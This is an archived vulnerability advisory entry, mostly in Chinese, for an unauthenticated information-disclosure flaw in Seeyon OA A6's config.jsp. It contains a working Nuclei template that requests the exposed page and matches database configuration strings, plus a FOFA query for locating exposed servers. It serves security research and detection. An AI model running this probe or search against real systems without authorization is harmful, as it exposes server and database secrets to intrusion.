---
title: 'seeyon-config-exposure: Seeyon OA A6 config.jsp - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: 致远
product: Seeyon OA A6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-config-exposure.yaml
biupoc_url: https://poc.biu.life/ti/dUMZ2jepmeMXsK4bzBjdDPz1bYodm9jfWTCfVkgUwB5QNs9jkcCF4guyQwDKl22uVDhNcB9kaYDXsn9v4aO5w_iDwEh4LTgNIfY-0Sq2Bq9J8SU7
references:
- https://www.greynoise.io/resources/noiseletter-march-2026
- https://viz.greynoise.io/tags/seeyon-oa-a6-config-jsp-sensitive-information-disclosure-attempt
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_153.html
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
---

# seeyon-config-exposure: Seeyon OA A6 config.jsp - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dUMZ2jepmeMXsK4bzBjdDPz1bYodm9jfWTCfVkgUwB5QNs9jkcCF4guyQwDKl22uVDhNcB9kaYDXsn9v4aO5w_iDwEh4LTgNIfY-0Sq2Bq9J8SU7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Seeyon OA A6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Seeyon OA A6 config.jsp page can be accessed without authorization, resulting in sensitive information leakage vulnerabilities, through which attackers can obtain sensitive information in the server

## PoC

```yaml
id: seeyon-config-exposure

info:
  name: Seeyon OA A6 config.jsp - Information Disclosure
  author: SleepingBag945
  severity: medium
  description: |
    The Seeyon OA A6 config.jsp page can be accessed without authorization, resulting in sensitive information leakage vulnerabilities, through which attackers can obtain sensitive information in the server
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20config.jsp%20%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="yyoa" && app="致远互联-OA"
  tags: seeyon,oa,config,info-leak,vuln

http:
  - raw:
      - |
        GET /yyoa/ext/trafaxserver/SystemManage/config.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DatabaseName="
          - "请在文本框内配置传真插件所需服务器的信息"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205906ed540e91717df1f0297faa9a7dde023295b3d05a53b48974fc6a156c6e1a022100bcc0e986c1d4707f704d9f01b911ed1be2984d599dd559528250ec4f70699a74:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-config-exposure-seeyon-oa-a6-config-jsp-information-disclosure.yaml`](../../pocs/2025/2025_seeyon-config-exposure-seeyon-oa-a6-config-jsp-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-config-exposure.yaml
- https://www.greynoise.io/resources/noiseletter-march-2026
- https://viz.greynoise.io/tags/seeyon-oa-a6-config-jsp-sensitive-information-disclosure-attempt
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_153.html
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://www.scribd.com/document/750003702/nykaa
